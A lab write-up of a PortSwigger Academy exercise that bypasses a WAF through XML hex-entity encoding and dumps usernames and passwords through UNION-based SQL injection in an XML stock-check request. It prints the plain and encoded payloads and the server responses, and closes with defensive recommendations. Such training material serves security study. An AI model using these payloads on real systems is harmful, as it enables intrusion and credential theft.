# Lab 17: SQL Injection with Filter Bypass via XML Encoding

## Lab Information

| Field | Details |
|---|---|
| Platform | PortSwigger Web Security Academy |
| Difficulty | Practitioner |
| Vulnerability | SQL Injection |
| Attack Technique | UNION-based SQL Injection |
| Filter Bypass Technique | XML Hexadecimal Entity Encoding |
| Database | PostgreSQL |
| Injection Point | `storeId` XML element |
| Tools | Burp Suite Community Edition, Hackvertor |
| Status | Solved |

**Official Lab:** https://portswigger.net/web-security/sql-injection/lab-sql-injection-with-filter-bypass-via-xml-encoding

---

## 1. Objective

Exploit a SQL injection vulnerability in an XML-based stock-check request while bypassing an application security filter using XML hexadecimal entity encoding.

The objective was to retrieve usernames and passwords from the database's `users` table.

## 2. Vulnerability Overview

The application contained a SQL injection vulnerability in the `storeId` element of its XML stock-check functionality.

However, the application also implemented a security filter that detected and blocked ordinary SQL injection payloads.

The vulnerability arose because the security filter and XML parser processed the input differently.

XML hexadecimal character references could be used to represent SQL characters without presenting the original keywords in their ordinary form to the filter.

After XML parsing, the encoded characters were decoded, allowing the application to process the resulting SQL expression.

## 3. Initial Reconnaissance

The stock-check functionality was intercepted using Burp Suite Proxy.

The request was transferred to Burp Repeater for testing.

### Original Request

```http
POST /product/stock HTTP/2
Content-Type: application/xml

<?xml version="1.0" encoding="UTF-8"?>
<stockCheck>
    <productId>1</productId>
    <storeId>1</storeId>
</stockCheck>
```

### Original Response

```http
HTTP/2 200 OK

699 units
```

The original request established the baseline application response.

## 4. Identifying the Injection Point

The `storeId` element was modified:

```xml
<storeId>1+1</storeId>
```

Observed response:

```http
HTTP/2 200 OK

736 units
```

The change in returned stock quantity suggested that the application was processing the supplied expression differently.

Further SQL injection testing was required to establish the vulnerability.

## 5. Security Filter Detection

A basic UNION-based SQL injection payload was tested:

```sql
1 UNION SELECT NULL
```

### Observed Response

```http
HTTP/2 403 Forbidden

"Attack detected"
```

This demonstrated that the application blocked the ordinary SQL injection payload.

The security filter prevented straightforward exploitation.

## 6. XML Hexadecimal Entity Encoding

Hackvertor was used to encode the SQL payload.

The following tag was used:

```text
<@hex_entities>SELECT</@hex_entities>
```

Encoded output:

```text
&#x53;&#x45;&#x4C;&#x45;&#x43;&#x54;
```

The encoded characters represent the original SQL keyword:

```sql
SELECT
```

XML hexadecimal character references were used to represent the SQL payload in an alternative form.

This enabled the encoded request to pass the application's filtering mechanism.

## 7. Testing the Encoded Payload

The original payload:

```sql
1 UNION SELECT NULL
```

Was encoded using Hackvertor's `hex_entities` tag.

The encoded request returned:

```http
HTTP/2 200 OK

699 units
null
```

A subsequent two-column UNION test returned:

```http
HTTP/2 200 OK

0 units
```

The important observation was that the encoded payload was no longer blocked by the filter.

## 8. Database Structure

The lab description disclosed that the database contained a table named:

```sql
users
```

The table contained two columns:

| Column | Description |
|---|---|
| `username` | Registered usernames |
| `password` | Corresponding passwords |

This information provided the basis for constructing the final UNION query.

## 9. Final Exploitation

The final SQL payload was:

```sql
1 UNION SELECT username || '~' || password FROM users
```

### Payload Explanation

| Component | Purpose |
|---|---|
| `1` | Original store identifier |
| `UNION SELECT` | Combines results from another SELECT query |
| `username` | Retrieves usernames |
| `||` | PostgreSQL string concatenation operator |
| `'~'` | Separates usernames from passwords |
| `password` | Retrieves corresponding passwords |
| `FROM users` | Specifies the target database table |

The payload was wrapped in Hackvertor's hexadecimal entity encoding:

```text
<@hex_entities>1 UNION SELECT username || '~' || password FROM users</@hex_entities>
```

### Encoded Payload

```text
&#x31;&#x20;&#x55;&#x4e;&#x49;&#x4f;&#x4e;&#x20;&#x53;&#x45;&#x4c;&#x45;&#x43;&#x54;&#x20;&#x75;&#x73;&#x65;&#x72;&#x6e;&#x61;&#x6d;&#x65;&#x20;&#x7c;&#x7c;&#x20;&#x27;&#x7e;&#x27;&#x20;&#x7c;&#x7c;&#x20;&#x70;&#x61;&#x73;&#x73;&#x77;&#x6f;&#x72;&#x64;&#x20;&#x46;&#x52;&#x4f;&#x4d;&#x20;&#x75;&#x73;&#x65;&#x72;&#x73;
```

### Server Response

```http
HTTP/2 200 OK
Content-Type: text/plain; charset=utf-8

carlos~[REDACTED]
699 units
wiener~[REDACTED]
administrator~[REDACTED]
```

The response confirmed successful retrieval of usernames and their corresponding passwords.

**Credential handling:** Actual passwords have been redacted from this public report.

## 10. Lab Completion Verification

PortSwigger displayed:

**Congratulations, you solved the lab!**

The lab was successfully completed.

## 11. Technical Findings

The exercise demonstrated:

1. The `storeId` XML element was vulnerable to SQL injection.
2. The application security filter blocked ordinary SQL injection syntax.
3. XML hexadecimal entity encoding bypassed the filtering mechanism.
4. Hackvertor simplified the encoding process.
5. PostgreSQL's `UNION SELECT` functionality enabled retrieval of data from another table.
6. PostgreSQL's `||` operator allowed usernames and passwords to be combined into a single output column.
7. Sensitive authentication information could be extracted through the stock-check functionality.

## 12. Security Impact

Successful exploitation could allow an attacker to:

- Bypass an application security filter.
- Extract usernames and passwords from database tables.
- Access confidential user information.
- Compromise user accounts using retrieved credentials.
- Potentially gain unauthorised access to other application functionality.

The exposure of authentication credentials represents a serious confidentiality and account-security risk.

## 13. Defensive Recommendations

### 1. Use Parameterized Queries

Applications should use prepared statements and parameterized queries instead of dynamically constructing SQL queries using untrusted input.

### 2. Validate XML Input

Apply strict validation to XML input and reject unexpected values.

### 3. Normalize Input Before Security Inspection

Security controls should inspect a consistently normalized representation of input.

Validation must account for alternate encodings and transformations before dangerous input reaches sensitive processing stages.

### 4. Avoid Relying Exclusively on WAF Rules

A Web Application Firewall should provide an additional security layer, not replace secure database query construction.

### 5. Apply Least Privilege

Database accounts should only have the permissions required for their intended operations.

### 6. Protect Authentication Credentials

Passwords should be stored using secure, salted password hashing algorithms rather than recoverable plaintext representations.

## 14. Lessons Learned

This lab demonstrated how differences between XML parsing and security-filter processing can create an opportunity for SQL injection filter bypass.

The most important lessons were:

- How to intercept and analyse XML requests.
- How to identify SQL injection in XML-based functionality.
- How security filters detect ordinary SQL injection syntax.
- How XML hexadecimal entity encoding works.
- How to use Hackvertor for payload transformation.
- How UNION-based SQL injection retrieves information from other database tables.
- How PostgreSQL string concatenation can combine multiple database values.
- Why WAF filtering alone cannot guarantee SQL injection protection.

## 15. References

- PortSwigger: SQL Injection
- PortSwigger: SQL Injection Filter Bypass via XML Encoding
- PostgreSQL Documentation: String Functions and Operators
- Hackvertor Burp Suite Extension
